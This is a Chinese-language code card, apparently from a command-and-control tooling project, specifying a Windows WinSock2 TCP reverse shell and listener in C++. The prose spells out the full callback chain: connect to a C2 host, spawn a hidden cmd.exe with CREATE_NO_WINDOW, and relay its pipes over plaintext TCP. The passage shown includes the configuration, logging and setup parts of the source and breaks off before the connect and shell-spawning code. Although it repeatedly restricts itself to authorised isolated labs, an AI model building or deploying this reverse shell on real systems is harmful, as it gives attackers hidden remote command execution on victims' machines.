# TCP 反向 shell 与监听骨架（WinSock2）
语言/运行时：C++17（MSVC x64） ｜ 平台与架构：Windows 10/11 x64 ｜ 依赖与版本：Windows SDK 10.0.22621（`winsock2.h`、`ws2tcpip.h`、`windows.h`）、`ws2_32.lib`、MSVC 19.3x（VS 2022 17.x 工具集）`cl`；子进程默认使用系统 `cmd.exe`（仅隔离靶场） ｜ 前提与权限：仅已授权隔离靶场或自有进程；普通用户权限即可，不写注册表、不装服务、不落盘；client 模式需能向 `<C2_HOST>:<C2_PORT>` 发起出站 TCP；listen 模式需能在 `<LISTEN_HOST>:<C2_PORT>` 绑定监听（端口未被占用；绑定特权端口或被 ACL 限制的端口需要相应权限） ｜ 动作：client 模式 `WSAStartup → socket → 非阻塞 connect + select 超时 → CreatePipe 三条管道 → SetHandleInformation + STARTUPINFOEX(PROC_THREAD_ATTRIBUTE_HANDLE_LIST) → CreateProcessW(CREATE_NO_WINDOW) → recv/WriteFile 与 ReadFile/send 双向转发`；listen 模式 `WSAStartup → socket → bind → listen → accept → 套接字与本进程 stdin/stdout 中继` ｜ 占位符：`<C2_HOST>`、`<C2_PORT>`、`<LISTEN_HOST>` ｜ 证据状态：文档核对

## 用途、输入与输出

本卡是旧式裸 TCP 反向 shell 通道与监听端的最小可编译骨架，对应需求行 R-C2X-06，源文件保存为 `TCP反向Shell.cpp`（UTF-8 无 BOM）。它只使用 WinSock2 与 Win32 进程/管道 API，演示一条完整的回连链：client 模式从靶机主动连到 `<C2_HOST>:<C2_PORT>`，用 `CreatePipe` 建立 stdin/stdout/stderr 三条匿名管道，把子进程的标准句柄重定向到管道端，以 `CREATE_NO_WINDOW` 启动 `cmd.exe /Q /D /K`，再由工作线程把套接字字节写入子进程 stdin、把子进程 stdout/stderr 发回套接字；listen 模式在同一程序中以 `bind → listen → accept` 接收一个回连，并把已接受的套接字与本进程 stdin/stdout 双向中继。

本卡**不套用** R-C2X-D03 的任务信封与 R-C2X-D04 的 HTTP 服务端 API：没有长度前缀帧、没有 `beacon/task/result/ack/error` 信封、没有 `/register`、`/poll`、`/result`、没有鉴权、编码与加密，连接上传输的是原始明文字节流。协议与日志/退出码分工如下：占位符、配置注入优先级、JSON Lines 日志字段与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；[协议与帧格式约定](../协议与帧格式约定.md)（R-C2X-D03）与 [server/API契约](../server/API契约.md)（R-C2X-D04）仅作对照，本卡不实现也不对接。该裸流仅用于教学对照与隔离靶场自测，不用于真实目标。

输入与输出：

- 配置：3 个占位符（见下表），合并顺序为 `命令行参数 > CSKF_* 环境变量 > 编译期默认宏`。本卡**不读取 JSON 配置文件**（未实现 D02 第 3.2 节第 3 步的 `cskf.json` 层，也没有 `--config` 参数，传入 `--config` 按未知参数退出 1），程序只读取配置与环境，不写任何磁盘文件。
- 命令行：`--mode client|listen`（默认 `client`）、`--c2-host`、`--c2-port`、`--listen-host`（仅 listen 模式 `bind` 使用）、`--connect-timeout-ms`（默认 `5000`，范围 `100`–`600000`；程序自检参数，不是 D02 占位符）、`--shell`（默认 `cmd.exe /Q /D /K`，仅 client 模式；程序选项，不是 D02 占位符：D02 未定义 `<SHELL_EXE>` 或 `<CONNECT_TIMEOUT>`，本卡不新增尖括号占位符）、`--help`。
- client 模式输入/输出：连上 `<C2_HOST>:<C2_PORT>` 后启动 `--shell` 指定的命令行；下行为“套接字 → 子进程 stdin”，上行为“子进程 stdout/stderr → 套接字”。`--shell` 默认 `cmd.exe /Q /D /K`（`/Q` 关闭回显，`/D` 禁用 AutoRun 注册表命令，`/K` 保留命令处理器并读取重定向 stdin；stdin 到达 EOF 时退出）。
- listen 模式输入/输出：在 `<LISTEN_HOST>:<C2_PORT>` 监听，接受 1 个连接后立即关闭监听套接字释放端口，把已接受套接字与本进程 stdin（→ 套接字）及 stdout（套接字 →）中继；对端关闭后退出 0。
- 日志：JSON Lines 写到 `stderr`（UTF-8 无 BOM，字段按 D02 第 4 节：`ts`、`level`、`component` 固定为 `tcprevshell`、`event`、`session_id`、`task_id`、`rc`、`msg`，可选 `err`、`remote_addr`、`bytes`、`duration_ms`）；本卡无任务信封，`session_id` 与 `task_id` 固定写空串 `""`。不写令牌、载荷正文与配置密钥；`msg` 只含模式、地址、端口、Win32/WSA 错误名与字节计数。
- 退出码：`0` 成功（正常结束或 Ctrl+C/Ctrl+Break 停止）；`1` 参数/配置错误（`E_ARG`、`E_NOT_FOUND`）；`2` 网络错误或超时（`E_NET`、`E_TIMEOUT`、`E_INTERNAL`）；`3` 校验失败（`E_VERIFY`，仅环境变量数字解析失败）；`4` 权限不足（`E_PERM`）。

### 占位符、注入与配置层级

| 占位符 | 类型与默认值（D02） | JSON 字段（本卡不读取） | 环境变量 | 编译期宏 | 本卡用途 |
| --- | --- | --- | --- | --- | --- |
| `<C2_HOST>` | host，默认 `127.0.0.1`（1–253 字符，仅主机/IP，不含 scheme、端口、路径） | `c2_host` | `CSKF_C2_HOST` | `CSKF_C2_HOST_DEFAULT` | client 模式 `connect` 目标主机；传 `--c2-host` 或环境变量覆盖 |
| `<C2_PORT>` | uint16，默认 `4444`（1–65535）；本卡为旧式裸 TCP 回环靶场使用卡内默认 4444，与 D02 通用表默认 `8443` 不同，取值范围不变 | `c2_port` | `CSKF_C2_PORT` | `CSKF_C2_PORT_DEFAULT` | client 模式目标端口与 listen 模式绑定端口（同一端口号） |
| `<LISTEN_HOST>` | host，默认 `127.0.0.1` | `listen_host` | `CSKF_LISTEN_HOST` | `CSKF_LISTEN_HOST_DEFAULT` | listen 模式 `bind` 的本地地址；默认只绑回环，绑 `0.0.0.0` 只允许在隔离靶场并配防火墙，结束后关闭监听 |

- 默认值只用于单机回环或隔离靶场：`127.0.0.1:4444` 与 `127.0.0.1`。源码不硬编码任何真实 C2 地址、域名、令牌、凭据与密钥。
- 注入示例（仅在隔离靶场当前会话临时设置，不写入用户级或系统级环境变量）：环境变量 `CSKF_C2_HOST=127.0.0.1`、`CSKF_C2_PORT=4444`、`CSKF_LISTEN_HOST=127.0.0.1`（PowerShell 用 `$env:CSKF_C2_HOST='127.0.0.1'`，Bash 用 `export CSKF_C2_PORT=4444`）；编译宏如构建行中的 `/DCSKF_C2_HOST_DEFAULT=\"127.0.0.1\"`、`/DCSKF_C2_PORT_DEFAULT=4444`、`/DCSKF_LISTEN_HOST_DEFAULT=\"127.0.0.1\"`（Bash 下单引号包住含双引号的宏值，如 `-DCSKF_C2_HOST_DEFAULT='"127.0.0.1"'`）。
- 优先级示例：`--c2-port 4455` 覆盖 `CSKF_C2_PORT=4444`，后者覆盖 `CSKF_C2_PORT_DEFAULT` 与 D02 通用默认 `8443`；`--c2-port` 非十进制整数退出 1（`E_ARG`），`CSKF_C2_PORT` 非十进制整数退出 3（`E_VERIFY`），最终值越界退出 1（`E_ARG`）。
- `<C2_HOST>`、`<LISTEN_HOST>` 仅允许 `[A-Za-z0-9.:-]`（IPv6 字面量可含 `:`，不带方括号）；格式不符退出 1（`E_ARG`）。`--shell` 必须是 1–8192 字节的合法 UTF-8 且非空，否则退出 1（`E_ARG`）。

### 日志与退出码

日志事件：`config.loaded`、`wsa.ready`、`pipe.created`、`process.created`（`msg` 带 `pid=`）、`connect.ok`、`connect.fail`、`bind.fail`、`listen.ready`、`listen.fail`、`accept.ok`、`accept.retry`、`accept.fail`、`forward.start`、`forward.peer_eof`、`forward.stream_eof`、`forward.stdin_closed`、`forward.error`、`forward.uplink_timeout`、`forward.downlink_timeout`、`stdin.eof`、`stdin.read_failed`、`stdin.disabled`、`stdin.thread_failed`、`stdin.cancel_timeout`、`process.exited`、`session.end`、`fatal`。`remote_addr` 只在存在对端时填写为 `IP:端口`（IPv6 用 `[IP]:端口`），监听就绪、绑定失败等尚无对端的日志不写该字段。

一条虚构的回环会话日志示例（时间戳、PID、字节数为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-22T08:00:00.125Z","level":"INFO","component":"tcprevshell","event":"connect.ok","session_id":"","task_id":"","rc":0,"msg":"tcp connection established","remote_addr":"127.0.0.1:4444","duration_ms":1}
{"ts":"2026-12-22T08:00:00.140Z","level":"INFO","component":"tcprevshell","event":"process.created","session_id":"","task_id":"","rc":0,"msg":"child process created: pid=12345","remote_addr":"127.0.0.1:4444"}
{"ts":"2026-12-22T08:00:03.210Z","level":"INFO","component":"tcprevshell","event":"session.end","session_id":"","task_id":"","rc":0,"msg":"session ended: reason=child exited downlink_bytes=26 uplink_bytes=123 child_code=0","err":"E_OK","remote_addr":"127.0.0.1:4444","bytes":149,"duration_ms":3085}
```
条件：仅在已授权隔离靶场运行；日志输出到 `stderr`，如需留存由调用方重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每条一行完整 JSON，可用 `jq -c .` 校验。
检测/噪声：日志是本程序自产记录，不是系统遥测；排查时按 `event`、`level`、`rc`、`err` 与 `remote_addr` 过滤。日志不含载荷正文，但 `msg` 含 PID、字节计数与 `--shell` 值（配置回显），属于本机操作留痕。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | 正常会话结束（对端关闭、子进程退出或 Ctrl+C/Ctrl+Break 停止均按成功收尾）；`--help` |
| 1 | `E_ARG` | 未知参数、缺值、`--mode` 非 `client`/`listen`、主机格式非法、端口越界或命令行端口非十进制、`--connect-timeout-ms` 非法或越界、`--shell` 为空或非法 UTF-8；listen 模式 `bind` 返回 `WSAEADDRNOTAVAIL`（绑定地址不属于本机） |
| 1 | `E_NOT_FOUND` | `CreateProcessW` 返回 `ERROR_FILE_NOT_FOUND` 或 `ERROR_PATH_NOT_FOUND`（`--shell` 指定程序不存在） |
| 2 | `E_NET` | `WSAStartup` 失败或未协商到 2.2；`getaddrinfo` 失败；`socket` 失败；`bind` 返回 `WSAEADDRINUSE`（端口被占用）等非权限类错误；`listen`/`accept`/`select` 失败；`connect` 被拒、不可达或重置；会话中 `recv`/`send` 失败（如 `WSAECONNRESET`） |
| 2 | `E_TIMEOUT` | `connect` 等待超过 `--connect-timeout-ms`（自身定时器到期返回 `WSAETIMEDOUT`，或系统返回 `WSAETIMEDOUT`） |
| 2 | `E_INTERNAL` | `CreatePipe` 非权限失败；`SetHandleInformation`、`InitializeProcThreadAttributeList`、`UpdateProcThreadAttribute`、`CreateEventW`、`CreateThread` 失败；`CreateProcessW` 其他错误；listen 模式写本地 stdout 失败 |
| 3 | `E_VERIFY` | 环境变量 `CSKF_C2_PORT` 不是十进制整数（D02 第 3.2 节环境变量数字解析失败） |
| 4 | `E_PERM` | listen 模式 `bind` 返回 `WSAEACCES`；`CreatePipe` 或 `CreateProcessW` 返回 `ERROR_ACCESS_DENIED` |

## 代码单元：完整可编译源码

下面一个代码块是完整可编译单元，保存为 `TCP反向Shell.cpp`（UTF-8 无 BOM），不依赖卡内未给出的自定义头文件、脚本或二进制；代码中逐段注释了关键参数、分支、失败条件与回收顺序。

```cpp
// TCP反向Shell.cpp
// R-C2X-06 旧式裸 TCP 反向 shell 与监听骨架（WinSock2，C++17 / MSVC x64）
// 反向连接端（--mode client，默认）：WSAStartup -> socket -> connect（带超时）
//   -> CreatePipe 三条匿名管道 -> STARTUPINFOEX/hStd* + CreateProcessW(CREATE_NO_WINDOW)
//   -> recv/WriteFile（套接字 -> 子进程 stdin）与 ReadFile/send（子进程 stdout/stderr -> 套接字）。
// 监听端（--mode listen）：WSAStartup -> socket -> bind -> listen -> accept -> 套接字与本进程 stdin/stdout 中继。
// 对端契约：本卡不套用 R-C2X-D03 任务信封与 R-C2X-D04 HTTP API，传输的是未经封装的原始字节流。
// 占位符、日志（JSON Lines 到 stderr）与退出码按 R-C2X-D02；默认值只指向回环靶场 127.0.0.1:4444。
// 安全边界：仅用于已授权隔离靶场或自有进程自测；明文协议、无鉴权、不加密，不用于真实目标。

#define _CRT_SECURE_NO_WARNINGS
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>

#include <algorithm>
#include <atomic>
#include <cerrno>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <string>
#include <vector>

#ifdef _MSC_VER
#pragma comment(lib, "ws2_32.lib")
#endif

// ---------------------------------------------------------------------------
// 一、编译期默认值与运行常量
// 默认值只用于单机回环或隔离靶场（D02 第 2 节）；命令行 > CSKF_* 环境变量 > 本处宏。
// <C2_HOST> 默认 127.0.0.1，<C2_PORT> 默认 4444（本卡旧式裸 TCP 回环端口），<LISTEN_HOST> 默认 127.0.0.1。
// ---------------------------------------------------------------------------
#ifndef CSKF_C2_HOST_DEFAULT
#define CSKF_C2_HOST_DEFAULT "127.0.0.1"
#endif
#ifndef CSKF_C2_PORT_DEFAULT
#define CSKF_C2_PORT_DEFAULT 4444
#endif
#ifndef CSKF_LISTEN_HOST_DEFAULT
#define CSKF_LISTEN_HOST_DEFAULT "127.0.0.1"
#endif

namespace {

const int kConnectTimeoutDefaultMs = 5000;   // --connect-timeout-ms 默认值：等待 TCP 建连完成 5 秒
const int kConnectTimeoutMinMs = 100;        // 超时下限 100 毫秒
const int kConnectTimeoutMaxMs = 600000;     // 超时上限 600000 毫秒（10 分钟）
const size_t kIoBufSize = 4096;              // recv/ReadFile 每次搬运的字节数（单次调用上限）
const DWORD kSelectSliceMs = 200;            // 等待 accept/recv 时每次 select 的最长阻塞，便于检查 Ctrl+C
const DWORD kPeerCloseGraceMs = 2000;        // 对端关闭后给子进程响应 stdin EOF 并自行退出的宽限时间
const DWORD kThreadStopWaitMs = 3000;        // 收尾时等待工作线程退出的最长时间
const DWORD kMaxConfigArgLen = 8192;         // --shell 命令行的字节上限（CreateProcessW 上限 32767 个宽字符）

// 进程级停止标志：控制台 Ctrl+C / Ctrl+Break / 关闭事件置位，由各等待循环分片检查后走清理路径。
volatile LONG g_stop = 0;
bool g_wsa_started = false;

BOOL WINAPI ctrl_handler(DWORD ctrl_type) {
    if (ctrl_type == CTRL_C_EVENT || ctrl_type == CTRL_BREAK_EVENT || ctrl_type == CTRL_CLOSE_EVENT) {
        InterlockedExchange(&g_stop, 1);
        return TRUE;
    }
    return FALSE;
}

// 日志上下文：本卡不使用 D03 会话/任务信封，session_id 与 task_id 固定为空串（D02 第 4 节允许）。
std::string g_session_id;
std::string g_task_id;

// 致命错误：携带进程退出码（0–4）与 D02 错误短码，由 main 统一记录 fatal 日志并按码返回。
struct Fatal {
    int code;
    std::string err;
    std::string msg;
};

[[noreturn]] void fatal(int code, const std::string& err, const std::string& msg) {
    throw Fatal{code, err, msg};
}

// ---------------------------------------------------------------------------
// 二、句柄与套接字 RAII 守卫（异常路径自动关闭，避免失败分支泄漏句柄与端口）
// ---------------------------------------------------------------------------
struct HandleGuard {
    HANDLE h = nullptr;
    HandleGuard() = default;
    explicit HandleGuard(HANDLE v) : h(v) {}
    ~HandleGuard() { reset(); }
    HandleGuard(const HandleGuard&) = delete;
    HandleGuard& operator=(const HandleGuard&) = delete;
    void reset(HANDLE v = nullptr) {
        if (h && h != INVALID_HANDLE_VALUE) CloseHandle(h);
        h = v;
    }
    HANDLE release() {
        HANDLE t = h;
        h = nullptr;
        return t;
    }
    explicit operator bool() const { return h && h != INVALID_HANDLE_VALUE; }
};

struct SocketGuard {
    SOCKET s = INVALID_SOCKET;
    SocketGuard() = default;
    ~SocketGuard() { reset(); }
    SocketGuard(const SocketGuard&) = delete;
    SocketGuard& operator=(const SocketGuard&) = delete;
    void reset(SOCKET v = INVALID_SOCKET) {
        if (s != INVALID_SOCKET) closesocket(s);
        s = v;
    }
    SOCKET release() {
        SOCKET t = s;
        s = INVALID_SOCKET;
        return t;
    }
};

struct AddrInfoGuard {
    addrinfo* p = nullptr;
    AddrInfoGuard() = default;
    ~AddrInfoGuard() { if (p) freeaddrinfo(p); }
    AddrInfoGuard(const AddrInfoGuard&) = delete;
    AddrInfoGuard& operator=(const AddrInfoGuard&) = delete;
};

// ---------------------------------------------------------------------------
// 三、日志（JSON Lines 到 stderr；字段顺序与截断按 D02 第 4 节，不写令牌/载荷）
// 多线程会同时写日志，用 SRWLOCK 串行化整行输出，避免两行交错。
// ---------------------------------------------------------------------------
SRWLOCK g_log_lock = SRWLOCK_INIT;

// RFC 3339 UTC 毫秒时间戳，形如 2026-12-22T08:00:00.123Z；GetSystemTime 返回 UTC。
std::string utc_now_ms_str() {
    SYSTEMTIME st;
    GetSystemTime(&st);
    char buf[40];
    std::snprintf(buf, sizeof(buf), "%04u-%02u-%02uT%02u:%02u:%02u.%03uZ",
                  static_cast<unsigned>(st.wYear), static_cast<unsigned>(st.wMonth), static_cast<unsigned>(st.wDay),
                  static_cast<unsigned>(st.wHour), static_cast<unsigned>(st.wMinute), static_cast<unsigned>(st.wSecond),
                  static_cast<unsigned>(st.wMilliseconds));
    return std::string(buf);
}

// 单调毫秒时钟：GetTickCount64 不受系统时间调整影响，用于超时与耗时统计。
unsigned long long monotonic_ms() {
    return static_cast<unsigned long long>(GetTickCount64());
}

// JSON 字符串转义：双引号、反斜杠与控制字符转义，其余字节原样写出（本程序日志为 ASCII 短句）。
void json_escape(std::string& out, const std::string& s) {
    out.push_back('"');
    for (const unsigned char c : s) {
        switch (c) {
            case '"': out += "\\\""; break;
            case '\\': out += "\\\\"; break;
            case '\b': out += "\\b"; break;
            case '\f': out += "\\f"; break;
            case '\n': out += "\\n"; break;
            case '\r': out += "\\r"; break;
            case '\t': out += "\\t"; break;
            default:
                if (c < 0x20) {
                    char b[8];
                    std::snprintf(b, sizeof(b), "\\u%04x", static_cast<unsigned>(c));
                    out += b;
                } else {
                    out.push_back(static_cast<char>(c));
                }
        }
    }
    out.push_back('"');
}

// 短句单行化并按字节截断到 256 字符以内（D02：msg 不含换行、≤256 字符）。
std::string one_line(const std::string& s) {
    std::string out;
    out.reserve(s.size());
    for (const char c : s) {
        if (c == '\r' || c == '\n') out.push_back(' ');
        else out.push_back(c);
    }
    if (out.size() > 256) {
        size_t cut = 256;
        while (cut > 0 && (static_cast<unsigned char>(out[cut]) & 0xC0) == 0x80) --cut;
        out.resize(cut);
    }
    return out;
}

// 写一条完整日志：ts/level/component/event/session_id/task_id/rc/msg 必出，其余可选字段不适用时省略。
void log_event(const char* level, const char* event, int rc, const std::string& msg,
               const std::string& err = std::string(), const std::string& remote_addr = std::string(),
               long long bytes = -1, long long duration_ms = -1) {
    std::string line;
    line.reserve(320);
    line += "{\"ts\":";
    json_escape(line, utc_now_ms_str());
    line += ",\"level\":";
    json_escape(line, level);
    line += ",\"component\":\"tcprevshell\",\"event\":";
    json_escape(line, event);
    line += ",\"session_id\":";
    json_escape(line, g_session_id);
    line += ",\"task_id\":";
    json_escape(line, g_task_id);
    line += ",\"rc\":";
    line += std::to_string(rc);
    line += ",\"msg\":";
    json_escape(line, one_line(msg));
    if (!err.empty()) {
        line += ",\"err\":";
        json_escape(line, err);
    }
    if (!remote_addr.empty()) {
        line += ",\"remote_addr\":";
        json_escape(line, remote_addr);
    }
    if (bytes >= 0) {
        line += ",\"bytes\":";
        line += std::to_string(bytes);
    }
    if (duration_ms >= 0) {
        line += ",\"duration_ms\":";
        line += std::to_string(duration_ms);
    }
    line += "}\n";
    AcquireSRWLockExclusive(&g_log_lock);
    std::fwrite(line.data(), 1, line.size(), stderr);
    std::fflush(stderr);
    ReleaseSRWLockExclusive(&g_log_lock);
}

// ---------------------------------------------------------------------------
// 四、Winsock 错误名与分类（D02 第 5 节：短码 -> 退出码分类）
// ---------------------------------------------------------------------------
const char* wsa_name(int e) {
    switch (e) {
        case WSAEWOULDBLOCK: return "WSAEWOULDBLOCK";
        case WSAEINPROGRESS: return "WSAEINPROGRESS";
        case WSAEALREADY: return "WSAEALREADY";
        case WSAEINTR: return "WSAEINTR";
        case WSAECONNREFUSED: return "WSAECONNREFUSED";
        case WSAETIMEDOUT: return "WSAETIMEDOUT";
        case WSAENETUNREACH: return "WSAENETUNREACH";
        case WSAEHOSTUNREACH: return "WSAEHOSTUNREACH";
        case WSAECONNRESET: return "WSAECONNRESET";
        case WSAECONNABORTED: return "WSAECONNABORTED";
        case WSAENOTCONN: return "WSAENOTCONN";
        case WSAESHUTDOWN: return "WSAESHUTDOWN";
        case WSAEADDRINUSE: return "WSAEADDRINUSE";
        case WSAEACCES: return "WSAEACCES";
        case WSAEADDRNOTAVAIL: return "WSAEADDRNOTAVAIL";
        case WSAENETDOWN: return "WSAENETDOWN";
        case WSAENETRESET: return "WSAENETRESET";
        case WSAENOTSOCK: return "WSAENOTSOCK";
        case WSAEINVAL: return "WSAEINVAL";
        case WSAEMFILE: return "WSAEMFILE";
        case WSAENOBUFS: return "WSAENOBUFS";
        case WSAEAFNOSUPPORT: return "WSAEAFNOSUPPORT";
        case WSAEPROTONOSUPPORT: return "WSAEPROTONOSUPPORT";
        case WSANOTINITIALISED: return "WSANOTINITIALISED";
        default: return "WSA_ERROR";
    }
}

// 错误短码加数值，例如 WSAECONNREFUSED (10061)；写入日志 err 字段与 fatal msg。
std::string wsa_desc(int e) {
    return std::string(wsa_name(e)) + " (" + std::to_string(e) + ")";
}

// ---------------------------------------------------------------------------
// 五、配置：命令行 > CSKF_* 环境变量 > 编译期默认宏（D02 第 2、3、6 节）
// 本卡只读取自己用到的 3 个占位符；--connect-timeout-ms 与 --shell 是程序自检参数（非 D02 占位符）。
// ---------------------------------------------------------------------------
struct Config {
    bool help = false;
    std::string mode = "client";                       // client=反向连接端；listen=监听端
    std::string c2_host = CSKF_C2_HOST_DEFAULT;        // <C2_HOST>
    unsigned int c2_port = static_cast<unsigned int>(CSKF_C2_PORT_DEFAULT);  // <C2_PORT>
    std::string listen_host = CSKF_LISTEN_HOST_DEFAULT; // <LISTEN_HOST>，仅 listen 模式 bind 使用
    int connect_timeout_ms = kConnectTimeoutDefaultMs;  // --connect-timeout-ms
    std::string shell_cmd = "cmd.exe /Q /D /K";         // --shell：仅 client 模式，创建子进程的命令行
};

void print_usage() {
    std::fputs(
        "usage: tcprevshell [--mode client|listen] [--c2-host HOST] [--c2-port PORT]\n"
        "                   [--listen-host HOST] [--connect-timeout-ms MS]\n"
        "                   [--shell \"COMMAND LINE\"] [--help]\n"
        "  client (default): connect to <C2_HOST>:<C2_PORT> and relay a child shell over TCP\n"
        "  listen          : bind <LISTEN_HOST>:<C2_PORT>, accept one peer and relay stdin/stdout\n"
        "  values: CLI > CSKF_C2_HOST / CSKF_C2_PORT / CSKF_LISTEN_HOST > compile-time defaults\n"
        "  defaults are loopback lab values only: 127.0.0.1:4444, shell \"cmd.exe /Q /D /K\"\n",
        stdout);
}

// 严格十进制整数：可选负号 + 数字，拒绝空白、尾随字符与溢出。
bool parse_dec(const std::string& raw, long long& out) {
    if (raw.empty() || raw.size() > 20) return false;
    size_t i = 0;
    if (raw[0] == '-') {
        i = 1;
        if (raw.size() == 1) return false;
    }
    for (size_t k = i; k < raw.size(); ++k) {
        if (raw[k] < '0' || raw[k] > '9') return false;
    }
    errno = 0;
    char* end = nullptr;
    const long long v = std::strtoll(raw.c_str(), &end, 10);
    if (errno == ERANGE || end != raw.c_str() + raw.size()) return false;
    out = v;
    return true;
}

// 主机名或地址字面量：仅 [A-Za-z0-9.:-]，长度 1–253；不含 scheme、端口（IPv6 冒号除外）与路径。
bool valid_host(const std::string& h) {
    if (h.empty() || h.size() > 253) return false;
    for (const char c : h) {
        const bool ok = (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') ||
                        c == '.' || c == '-' || c == ':';
        if (!ok) return false;
    }
    return true;
}

// UTF-8 -> UTF-16：MB_ERR_INVALID_CHARS 拒绝非法序列，用于 --shell 命令行转换。
std::wstring utf8_to_wide_strict(const std::string& s, bool& ok) {
    ok = true;
    if (s.empty()) return std::wstring();
    const int need = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.data(), static_cast<int>(s.size()), nullptr, 0);
    if (need <= 0) { ok = false; return std::wstring(); }
    std::wstring w(static_cast<size_t>(need), L'\0');
    if (MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.data(), static_cast<int>(s.size()), &w[0], need) <= 0) {
        ok = false;
        return std::wstring();
    }
    return w;
}

Config load_config(int argc, char** argv) {
    // 1) 收集命令行选项：未知参数、缺值、重复 --help 之外的语法问题都按 E_ARG 退出 1。
    std::vector<std::pair<std::string, std::string>> cli;
    for (int i = 1; i < argc; ++i) {
        const std::string a = argv[i];
        if (a == "--help") {
            Config c;
            c.help = true;
            return c;
        }
        const bool is_opt = a == "--mode" || a == "--c2-host" || a == "--c2-port" || a == "--listen-host" ||
                            a == "--connect-timeout-ms" || a == "--shell";
        if (!is_opt) fatal(1, "E_ARG", "unknown argument: " + a);
        if (i + 1 >= argc) fatal(1, "E_ARG", "missing value for " + a);
        cli.emplace_back(a, argv[++i]);
    }
    auto cli_get = [&](const std::string& name, std::string& out) -> bool {
        bool found = false;
        for (const auto& kv : cli) {
            if (kv.first == name) { out = kv.second; found = true; }
        }
        return found;
    };
    auto env_get = [](const char* name, std::string& out) -> bool {
        const char* v = std::getenv(name);
        if (!v || !*v) return false;
        out = v;
        return true;
    };

    Config cfg;

    // 2) 字符串字段：命令行 > 环境变量 > 编译期默认。端口与超时单独按整数解析。
    auto pick_str = [&](const char* opt, const char* env_name, const std::string& def) -> std::string {
        std::string v;
        if (cli_get(opt, v)) return v;
        if (env_name && env_get(env_name, v)) return v;
        return def;
    };
    cfg.mode = pick_str("--mode", nullptr, "client");
    cfg.c2_host = pick_str("--c2-host", "CSKF_C2_HOST", CSKF_C2_HOST_DEFAULT);
    cfg.listen_host = pick_str("--listen-host", "CSKF_LISTEN_HOST", CSKF_LISTEN_HOST_DEFAULT);
    cfg.shell_cmd = pick_str("--shell", nullptr, "cmd.exe /Q /D /K");

    // 3) <C2_PORT>：命令行或环境变量给非十进制整数时，按 D02 第 3.2 节分别退出 1（E_ARG）与 3（E_VERIFY）；
    //    最终范围 1–65535（D02 第 2.2 节），越界退出 1（E_ARG）。
    {
        long long v = static_cast<long long>(CSKF_C2_PORT_DEFAULT);
        std::string raw;
        if (cli_get("--c2-port", raw)) {
            if (!parse_dec(raw, v)) fatal(1, "E_ARG", "--c2-port must be a decimal integer");
        } else if (env_get("CSKF_C2_PORT", raw)) {
            if (!parse_dec(raw, v)) fatal(3, "E_VERIFY", "CSKF_C2_PORT is not a decimal integer");
        }
        if (v < 1 || v > 65535) fatal(1, "E_ARG", "c2_port out of range 1-65535");
        cfg.c2_port = static_cast<unsigned int>(v);
    }

    // 4) --connect-timeout-ms：程序自检参数，默认 5000，范围 100–600000；非数字或越界退出 1（E_ARG）。
    {
        std::string raw;
        if (cli_get("--connect-timeout-ms", raw)) {
            long long v = 0;
            if (!parse_dec(raw, v)) fatal(1, "E_ARG", "--connect-timeout-ms must be a decimal integer");
            if (v < kConnectTimeoutMinMs || v > kConnectTimeoutMaxMs) {
                fatal(1, "E_ARG", "--connect-timeout-ms out of range 100-600000");
            }
            cfg.connect_timeout_ms = static_cast<int>(v);
        }
    }

    // 5) 校验最终配置：模式枚举手写检查；主机格式与 --shell 内容不合法退出 1（E_ARG）。
    if (cfg.mode != "client" && cfg.mode != "listen") fatal(1, "E_ARG", "--mode must be client or listen");
    if (!valid_host(cfg.c2_host)) fatal(1, "E_ARG", "c2_host format is invalid (host only, no scheme/port/path)");
    if (!valid_host(cfg.listen_host)) fatal(1, "E_ARG", "listen_host format is invalid");
    if (cfg.mode == "client") {
        if (cfg.shell_cmd.empty() || cfg.shell_cmd.size() > kMaxConfigArgLen) {
            fatal(1, "E_ARG", "--shell must be 1-8192 bytes of UTF-8 and not empty");
        }
        bool utf8_ok = false;
        const std::wstring w = utf8_to_wide_strict(cfg.shell_cmd, utf8_ok);
        if (!utf8_ok || w.empty()) fatal(1, "E_ARG", "--shell is not valid UTF-8");
    }
    return cfg;
}

// ---------------------------------------------------------------------------
// 六、套接字地址与中继辅助
// ---------------------------------------------------------------------------
// 把 sockaddr 转为 "IP:端口"（IPv6 加方括号），只写数字地址，不含主机名与 userinfo。
std::string sockaddr_to_string(const sockaddr* sa, int len) {
    char host[NI_MAXHOST];
    char serv[NI_MAXSERV];
    host[0] = '\0';
    serv[0] = '\0';
    if (getnameinfo(sa, len, host, sizeof(host), serv, sizeof(serv), NI_NUMERICHOST | NI_NUMERICSERV) != 0) {
        return std::string("unknown");
    }
    const std::string h(host);
    if (h.find(':') != std::string::npos) return "[" + h + "]:" + serv;
    return h + ":" + serv;
}

// 向 HANDLE（子进程 stdin 管道或本进程 stdout）写完整个缓冲区；同步写管道可能因缓冲满而阻塞。
bool write_all(HANDLE h, const char* data, size_t n, DWORD* err_out) {
    size_t off = 0;
    while (off < n) {
        DWORD written = 0;
        if (!WriteFile(h, data + off, static_cast<DWORD>(n - off), &written, nullptr)) {
            if (err_out) *err_out = GetLastError();
            return false;
        }
        if (written == 0) {
            if (err_out) *err_out = ERROR_NO_DATA;
            return false;
        }
        off += written;
    }
    return true;
}

// 把事件对象/线程等错误路径的 CreateThread 失败分类为 E_INTERNAL（退出码 2）。
[[noreturn]] void fatal_thread(const char* what, DWORD win32_err) {
    fatal(2, "E_INTERNAL", std::string("CreateThread failed for ") + what + ": win32=" + std::to_string(win32_err));
}

// ---------------------------------------------------------------------------
// 七、反向连接端（client）：connect（非阻塞 + select 超时）-> 三管道 -> CreateProcessW -> 双向转发线程
// ---------------------------------------------------------------------------

// 共享中继状态：只允许单会话，放在静态存储区；收尾超时返回后工作线程即使尚未退出也不会访问已销毁的栈对象。
struct RelayState {
    SOCKET sock = INVALID_SOCKET;                 // 已连接的 TCP 套接字
